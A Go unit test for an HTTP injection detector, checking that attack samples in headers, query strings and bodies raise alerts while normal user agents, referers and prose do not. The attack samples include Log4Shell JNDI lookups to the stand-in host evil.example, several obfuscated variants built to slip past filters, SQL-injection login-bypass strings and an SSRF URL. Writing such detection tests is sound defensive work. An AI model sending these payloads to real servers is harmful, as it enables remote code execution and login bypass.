package injection

import (
	"testing"

	"github.com/1sec-project/1sec/internal/core"
)

func TestHeadersAndClosedQuoteComments(t *testing.T) {
	s := New()
	s.patterns = compilePatterns()
	alerts := func(details map[string]interface{}) int {
		ev := core.NewSecurityEvent("test", "http_request", core.SeverityInfo, "")
		ev.Details = details
		n := 0
		for field, value := range extractScanFields(ev) {
			n += len(s.AnalyzeInput(value, field))
		}
		return n
	}
	header := func(name, value string) map[string]interface{} {
		return map[string]interface{}{"headers": map[string]interface{}{name: value}}
	}
	for name, d := range map[string]map[string]interface{}{
		"jndi agent":   header("User-Agent", "${jndi:ldap://evil.example/a}"),
		"jndi referer": header("referer", "${jndi:rmi://evil.example/a}"),
		"jndi nested":  header("X-Api-Version", "${${lower:j}ndi:ldap://evil.example/x}"),
		"admin":        {"body": "user=admin'--&pass=x"},
		"admin hash":   {"query": "user=admin'#"},
		"bracket":      {"query": "id=a')--"},
		"jndi split":   header("User-Agent", "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://evil.example/a}"),
		"jndi env":     header("User-Agent", "${${env:X:-j}ndi${env:X:-:}${lower:l}dap://evil.example/a}"),
		"jndi list":    {"headers": map[string]interface{}{"User-Agent": []interface{}{"curl/8", "${jndi:ldap://evil.example/a}"}}},
		"jndi text":    {"headers": "Host: a\r\nUser-Agent: ${jndi:ldap://evil.example/a}\r\n"},
		"dash":         {"body": "user=admin'-- -&pass=x"},
		"space":        {"body": "user=admin' -- "},
		"body ssrf":    {"body": "url=http://0.0.0.0:8080/"},
	} {
		if alerts(d) == 0 {
			t.Errorf("%s: no detection", name)
		}
	}
	for name, d := range map[string]map[string]interface{}{
		"firefox":    header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0"),
		"chrome":     header("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36"),
		"chrome 140": header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"),
		"intranet":   header("Referer", "http://10.0.0.5/dashboard"),
		"localhost":  header("Referer", "http://localhost:3000/"),
		"shell text": {"body": "text=${HOME:-/root} is a default"},
		"bot":        header("User-Agent", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
		"curl":       header("User-Agent", "curl/8.9.1"),
		"referer":    header("Referer", "https://www.example.com/search?q=red+shoes&page=2"),
		"proxy":      header("X-Forwarded-For", "10.1.2.3, 10.4.5.6"),
		"prose":      {"body": "text=She said 'later' -- then left"},
		"names":      {"body": "name=O'Brien#2&city=Cork"},
	} {
		if n := alerts(d); n != 0 {
			t.Errorf("%s: %d false detections", name, n)
		}
	}
}
